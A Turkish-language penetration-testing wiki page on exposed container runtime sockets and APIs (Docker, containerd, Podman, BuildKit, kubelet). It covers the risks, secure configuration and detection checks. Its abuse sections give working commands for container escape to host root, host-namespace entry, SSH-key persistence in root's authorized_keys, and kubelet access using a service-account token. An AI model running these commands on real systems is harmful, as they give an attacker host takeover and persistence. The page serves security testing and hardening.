# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>Çalışma Zamanı API'si ve Daemon Erişimi

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Genel Bakış

Gerçek dünyadaki birçok konteyner ihlali, ad alanı kaçışıyla hiç başlamaz. Bunlar, çalışma zamanı denetim düzlemine erişimle başlar. Bir iş yükü, bağlanmış bir Unix soketi veya dışa açılmış bir TCP dinleyicisi üzerinden `dockerd`, `containerd`, CRI-O, Podman ya da kubelet ile iletişim kurabiliyorsa, saldırgan daha fazla ayrıcalığa sahip yeni bir konteyner oluşturulmasını isteyebilir, ana makinenin dosya sistemini bağlayabilir, ana makinenin ad alanlarına katılabilir veya hassas düğüm bilgilerini alabilir. Bu durumlarda gerçek güvenlik sınırı çalışma zamanı API'sidir ve bu API'nin ele geçirilmesi, işlevsel olarak ana makinenin ele geçirilmesine yakındır.

Bu nedenle çalışma zamanı soketlerinin dışa açılması, çekirdek korumalarından ayrı olarak belgelenmelidir. Olağan seccomp, yetenekler ve MAC kısıtlamalarına sahip bir konteynerin içinde `/var/run/docker.sock` veya `/run/containerd/containerd.sock` bağlıysa, ana makinenin ele geçirilmesine yalnızca tek bir API çağrısı kalmış olabilir. Mevcut konteynerin çekirdek yalıtımı tasarlandığı gibi kusursuz çalışırken bile çalışma zamanı yönetim düzlemi tamamen dışarıya açık kalabilir.

## <span class="translation-source-anchor" id="daemon-access-models"></span>Daemon Erişim Modelleri

Docker Engine, ayrıcalıklı API'sini geleneksel olarak `unix:///var/run/docker.sock` adresindeki yerel Unix soketi üzerinden sunar. Geçmişte bu API, `tcp://0.0.0.0:2375` gibi TCP dinleyicileri veya `2376` numaralı TLS korumalı bir dinleyici üzerinden uzaktan da erişime açılmıştır. Daemon'ı güçlü TLS ve istemci kimlik doğrulaması olmadan uzaktan erişime açmak, Docker API'sini fiilen uzaktan kök erişimi sağlayan bir arayüze dönüştürür.

containerd, CRI-O, Podman ve kubelet de benzer, yüksek etki alanlarına sahip yüzeyler sunar. Adlar ve iş akışları farklı olsa da mantık aynıdır. Arayüz, çağıranın iş yükleri oluşturmasına, ana makine yollarını bağlamasına, kimlik bilgilerini almasına veya çalışan konteynerleri değiştirmesine olanak tanıyorsa, ayrıcalıklı bir yönetim kanalıdır ve buna göre ele alınmalıdır.

Konteyner yönetimi için kullanılan bir web arayüzü, yerel hesaba doğrudan soket erişimi vermeden de aynı güvenlik sınırını açığa çıkarabilir. Örneğin, [Portainer issue #493](https://github.com/portainer/portainer/issues/493), eski bir 1.11.1 sürümünde kimlik doğrulaması olmadan yönetici parolasının sıfırlanabildiğini belgelemiştir. Yerel ağdan erişilebilen bir arayüzü yalnızca inceleme için ipucu olarak değerlendirin: yüklü sürümü ve kimlik doğrulama davranışını, gerçek yönetici denetimini ve yönetilen uç noktasının yazılabilir bir ana makine bağlamasıyla konteyner oluşturup oluşturamadığını doğrulayın. [Portainer belgelerinde](https://docs.portainer.io/admin/environments/add/docker/socket), soket üzerinden yönetim için Docker soketine erişim gerektiği belirtilir; köksüz veya kısıtlı bir uç nokta, ana makine üzerindeki etkiyi değiştirir. Yalnızca bir süreç adına, bağlantı noktasına veya sürüm metnine bakarak kimlik doğrulama açığı ya da ana makinede kök erişimi olduğunu varsaymayın.

Kontrol edilmeye değer yaygın yerel yollar:

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

Daha eski veya daha özel yığınlarda `dockershim.sock`, `frakti.sock` ya da `rktlet.sock` gibi uç noktalar da bulunabilir. Bunlara modern ortamlarda daha seyrek rastlanır; ancak karşılaşıldıklarında aynı dikkatle ele alınmalıdırlar, çünkü bunlar sıradan uygulama soketleri değil, çalışma zamanı denetim yüzeyleridir.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>Yönetim proxy'sinde eşdeğer Docker API bağlama biçimlerini doğrulayın

Bir yönetim arayüzü, ana makine bağlama bağlarını yasaklarken kapsayıcı oluşturulmasına izin verebilir. Hem `HostConfig.Binds` dizeleri hem de `HostConfig.Mounts` nesneleri Docker API üzerinden bağlama bağlantısı isteyebilir. Portainer'ın kapsayıcı oluşturma proxy'si `Binds` alanını denetliyor, ancak `Type: "bind"` içeren `Mounts` girdilerini gözden kaçırıyordu. Kapsayıcı oluşturma yetkisi olan, kimliği doğrulanmış bir yönetici olmayan kullanıcı, bağlama bağlantısı kısıtlamasına rağmen alternatif alanı kullanabilirdi.<sup>[[3]](#references)[[4]](#references)</sup> İstek gövdesinin ilgili bölümü:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

Etkilenen proxy isteği kabul ederse daemon, kaynağı kendi ayrıcalıklarıyla bağlar; salt okunur olmayan bir bağlama, ana makine dosyalarını kapsayıcıya açığa çıkarabilir. Bu, proxy'deki bir yetkilendirme açığıdır; Docker daemon'una kimlik doğrulamasız erişim değildir. Proxy'nin bağlama bağlantısı kısıtlamasını değerlendirirken her iki API biçimini de test edin.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>Güvenli Uzaktan Erişim

Daemon'ın yerel soketin dışına açılması gerekiyorsa bağlantı TLS ile korunmalı ve tercihen karşılıklı kimlik doğrulaması kullanılmalıdır; böylece daemon istemciyi, istemci de daemon'ı doğrular. Kolaylık olsun diye Docker daemon'unu düz HTTP üzerinden erişime açma alışkanlığı, kapsayıcı yönetimindeki en tehlikeli hatalardan biridir; çünkü API, ayrıcalıklı kapsayıcıları doğrudan oluşturabilecek kadar güçlüdür.

Geçmişte kullanılan Docker yapılandırma kalıbı şöyleydi:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

systemd tabanlı ana makinelerde daemon iletişimi `fd://` biçiminde de görünebilir; bu, sürecin soketi doğrudan kendisinin bağlaması yerine systemd tarafından önceden açılmış bir soketi devraldığı anlamına gelir. Önemli olan tam sözdizimi değil, güvenlik açısından doğurduğu sonuçtur. Daemon sıkı izinlerle korunan yerel bir soketin ötesinde dinlemeye başladığı anda, aktarım güvenliği ve istemci kimlik doğrulaması isteğe bağlı ek sıkılaştırmalar olmaktan çıkar ve zorunlu hâle gelir.

## <span class="translation-source-anchor" id="abuse"></span>Kötüye Kullanım

Bir çalışma zamanı soketi varsa bunun hangisi olduğunu, uyumlu bir istemcinin bulunup bulunmadığını ve ham HTTP ya da gRPC erişiminin mümkün olup olmadığını doğrulayın:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

Bu komutlar; çalışmayan bir yolu, bağlanmış ancak erişilemeyen bir soketi ve çalışan ayrıcalıklı bir API'yi birbirinden ayırmaya yarar. İstemci başarılı olursa sıradaki soru, API'nin ana makine bağlama bağlantısı veya ana makine ad alanı paylaşımıyla yeni bir kapsayıcı başlatıp başlatamayacağıdır.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>İstemci Yüklü Değilse

`docker`, `podman` ya da kullanımı kolay başka bir CLI bulunmaması, soketin güvenli olduğu anlamına gelmez. Docker Engine, Unix soketi üzerinden HTTP konuşur; Podman ise `podman system service` aracılığıyla hem Docker uyumlu bir API hem de Libpod'a özgü bir API sunar. Bu, yalnızca `curl` bulunan minimal bir ortamın bile daemon'ı yönetmeye yetebileceği anlamına gelir:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

`open_basedir` ile kısıtlanmış PHP kodu çalıştırma senaryolarında, PHP sürecinin işletim sistemi düzeyinde bağlanma izni varsa [Unix soketi bağlantıları ayrı bir erişim yolu olmaya devam eder](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir).

Bu, istismar sonrası süreçte önemlidir; çünkü savunmacılar bazen alışılmış istemci ikililerini kaldırırken yönetim soketini bağlı bırakır. Podman ana makinelerinde, yüksek değerli yolun rootful ve rootless dağıtımlarda farklı olduğunu unutmayın: rootful hizmet örnekleri için `unix:///run/podman/podman.sock`, rootless olanlar içinse `unix://$XDG_RUNTIME_DIR/podman/podman.sock`.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>Tam Örnek: Docker Soketi Üzerinden Ana Makinede Root Yetkisi

`docker.sock` erişilebilirse, klasik kaçış yöntemi ana makinenin kök dosya sistemini bağlayan yeni bir kapsayıcı başlatıp ardından içine `chroot` yapmaktır:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

Bu, Docker arka plan hizmeti üzerinden ana makinede doğrudan root yetkisiyle kod yürütülmesini sağlar. Etkisi dosyaları okumakla sınırlı değildir. Saldırgan, yeni kapsayıcının içindeyken ana makine dosyalarını değiştirebilir, kimlik bilgilerini ele geçirebilir, kalıcılık sağlayabilir veya ek ayrıcalıklı iş yükleri başlatabilir.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>Tam Örnek: Docker Soketi Üzerinden Ana Makine Ad Alanlarına Erişim

Saldırgan yalnızca dosya sistemine erişmek yerine ad alanlarına girmeyi tercih ederse:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

Bu yol, mevcut kapsayıcıdan yararlanmak yerine çalışma zamanından ana makinenin ad alanlarına açıkça erişen yeni bir kapsayıcı oluşturmasını isteyerek ana makineye ulaşır.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Docker Soketiyle Kalıcılık Sağlama Yöntemi

Çalışma zamanı denetimi, tek seferlik bir kabuk açmak yerine kalıcılık sağlamak için de kullanılabilir. Genel yöntem; ana makine bağlaması olan bir yardımcı kapsayıcı oluşturmak, bağlanan ana makine dosya sistemine yetkili erişim bilgileri veya bir başlangıç kancası yazmak ve ardından ana makinenin bunu kullandığını doğrulamaktır.

Örnek biçim:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

Operatörün kanıtlamak istediği şeye bağlı olarak aynı yöntem systemd birimlerini, cron parçalarını, uygulama başlangıç dosyalarını veya SSH anahtarlarını hedef alabilir. Önemli olan, kalıcı değişikliğin özgün kapsayıcıya ek ayrıcalıklar kazandırılarak değil, çalışma zamanı arka plan hizmetinin ana makine düzeyindeki dosya sistemi yetkisiyle yapılmasıdır.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>Ham Docker API'siyle Yardımcı Kapsayıcıya Geçiş

Docker CLI yüklü değilse aynı ana makine bağlamalı yardımcı kapsayıcı akışı, Unix soketi üzerinden HTTP kullanılarak yürütülebilir. Genel akış şöyledir: API'yi doğrulayın, ana makine bağlama noktası olan bir yardımcı kapsayıcı oluşturun, başlatın, bir exec örneği oluşturun ve bu exec'i başlatın.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

Son `/exec/<id>/start` isteği, döndürülen exec kimliğine bağlıdır; ancak güvenlik açısından önemli olan, JSON ayrıntılarının tam biçiminden bağımsızdır: root yetkisiyle çalışan bir Docker arka plan hizmetine ham API erişimi, daha güçlü bir yardımcı iş yükü talep etmek için yeterlidir.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>Tam Örnek: containerd Soketi

Bağlanmış bir `containerd` soketi de genellikle aynı derecede tehlikelidir:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Docker'a daha çok benzeyen bir istemci varsa, `nerdctl` tanıdık `--privileged`, `--pid=host` ve `-v` gibi seçenekleri sunduğu için `ctr`'den daha kullanışlı olabilir:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

Etkisi yine ana makinenin ele geçirilmesidir. Docker'a özgü araçlar bulunmasa bile başka bir çalışma zamanı API'si aynı yönetim gücünü sağlayabilir. Kubernetes düğümlerinde `crictl`, CRI uç noktasıyla doğrudan iletişim kurduğu için keşif ve kapsayıcılarla etkileşim açısından da yeterli olabilir.

### <span class="translation-source-anchor" id="buildkit-socket"></span>BuildKit Soketi

`buildkitd` gözden kolayca kaçabilir; çünkü insanlar onu çoğu zaman "yalnızca derleme arka ucu" olarak düşünür. Ancak arka plan hizmeti hâlâ ayrıcalıklı bir denetim düzlemidir. Erişilebilir bir `buildkitd.sock`, saldırganın rastgele derleme adımları çalıştırmasına, çalışan yeteneklerini incelemesine, ele geçirilmiş ortamdan yerel bağlamları kullanmasına, ve arka plan hizmeti bunlara izin verecek şekilde yapılandırılmışsa `network.host` veya `security.insecure` gibi tehlikeli yetkilendirmeler talep etmesine olanak tanıyabilir.

İlk etapta yapılabilecek yararlı etkileşimler:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

Arka plan hizmeti derleme isteklerini kabul ediyorsa, güvensiz yetkilendirmelerin kullanılabilir olup olmadığını sınayın:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

Kesin etki, arka plan hizmetinin yapılandırmasına bağlıdır; ancak esnek yetkilendirmelere sahip, root yetkisiyle çalışan bir BuildKit hizmeti zararsız bir geliştirici kolaylığı değildir. Özellikle CI çalıştırıcılarında ve paylaşılan derleme düğümlerinde bunu, yönetim açısından değeri yüksek başka bir saldırı yüzeyi olarak değerlendirin.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>TCP Üzerinden Kubelet API'si

Kubelet bir kapsayıcı çalışma zamanı değildir; ancak yine de düğüm yönetim düzleminin bir parçasıdır ve çoğu zaman aynı güven sınırı tartışmasının içinde yer alır. Kubelet'in güvenli bağlantı noktası `10250` iş yükünden erişilebiliyorsa veya düğüm kimlik bilgileri, kubeconfig dosyaları ya da proxy yetkileri açığa çıkmışsa saldırgan Pod'ları listeleyebilir, günlükleri alabilir, ya da Kubernetes API sunucusunun kabul yoluna hiç dokunmadan düğümdeki kapsayıcılarda komut çalıştırabilir.

Önce kolayca yapılabilecek keşiflerle başlayın:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

Kubelet veya API sunucusu proxy yolu `exec` işlemine izin veriyorsa WebSocket destekli bir istemci bunu düğümdeki diğer kapsayıcılarda kod çalıştırmaya dönüştürebilir. `nodes/proxy` kaynağı üzerinde yalnızca `get` izninin bile göründüğünden daha tehlikeli olmasının nedeni de budur: istek, komut çalıştıran kubelet uç noktalarına yine de ulaşabilir ve kubelet ile kurulan bu doğrudan etkileşimler normal Kubernetes denetim günlüklerinde görünmez.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>Kontroller

Bu kontrollerin amacı, kapsayıcının güven sınırının dışında kalması gereken herhangi bir yönetim düzlemine erişip erişemediğini belirlemektir.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

Burada dikkat edilmesi gerekenler:

- Bağlanmış bir çalışma zamanı soketi genellikle yalnızca bilgi ifşası değil, doğrudan bir yönetim yetkisidir.
- TLS kullanmayan `2375` TCP dinleyicisi, uzaktan sistemin ele geçirilmesine yol açan bir durum olarak değerlendirilmelidir.
- `DOCKER_HOST` gibi ortam değişkenleri çoğu zaman iş yükünün ana makinenin çalışma zamanıyla iletişim kuracak şekilde tasarlandığını gösterir.

## <span class="translation-source-anchor" id="runtime-defaults"></span>Çalışma Zamanı Varsayılanları

| Çalışma zamanı / platform | Varsayılan durum | Varsayılan davranış | Yaygın manuel zayıflatma yöntemleri |
| --- | --- | --- | --- |
| Docker Engine | Varsayılan olarak yerel Unix soketi | `dockerd` yerel soketi dinler ve arka plan süreci genellikle root yetkileriyle çalışır | `/var/run/docker.sock` bağlamak, `tcp://...:2375` adresini açığa çıkarmak, `2376` üzerinde zayıf TLS kullanmak veya hiç TLS kullanmamak |
| Podman | Varsayılan olarak arka plan süreci kullanmayan CLI | Sıradan yerel kullanım için uzun süre çalışan ayrıcalıklı bir arka plan hizmeti gerekmez; `podman system service` etkinleştirildiğinde API yuvaları yine de dışarıya açılabilir | `podman.sock` dosyasını dışarıya açmak, hizmeti geniş kapsamlı çalıştırmak, rootful API kullanımı |
| containerd | Yerel ayrıcalıklı yuva | Yerel yuva üzerinden sunulan ve genellikle üst düzey araçlar tarafından kullanılan yönetim API'si | `containerd.sock` dosyasını bağlamak, `ctr` veya `nerdctl` erişimini geniş kapsamlı sunmak, ayrıcalıklı ad alanlarını dışarıya açmak |
| CRI-O | Yerel ayrıcalıklı yuva | CRI uç noktası, düğümdeki güvenilir bileşenlerin kullanımı için tasarlanmıştır | `crio.sock` dosyasını bağlamak, CRI uç noktasını güvenilmeyen iş yüklerine açmak |
| Kubernetes kubelet | Düğüm yerelindeki yönetim API'si | Kubelet, Pod'lara geniş kapsamlı biçimde erişilebilir olmamalıdır; kimlik doğrulama ve yetkilendirmeye bağlı olarak erişim, Pod durumunu, kimlik bilgilerini ve yürütme özelliklerini açığa çıkarabilir | kubelet yuvalarını veya sertifikalarını bağlamak, kubelet kimlik doğrulamasının zayıf olması, ana makine ağıyla birlikte erişilebilir kubelet uç noktası |



## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [containerd yuvasının istismarı, 1. bölüm](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Kubernetes API Sunucusu Atlatma Riskleri](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Portainer güvenlik duyurusu - HostConfig.Mounts aracılığıyla bağlama noktası kısıtlamasının atlatılması](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - Sanallaştırma Güvenliği: ESXi ve Proxmox Fidye Yazılımı Vakaları](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
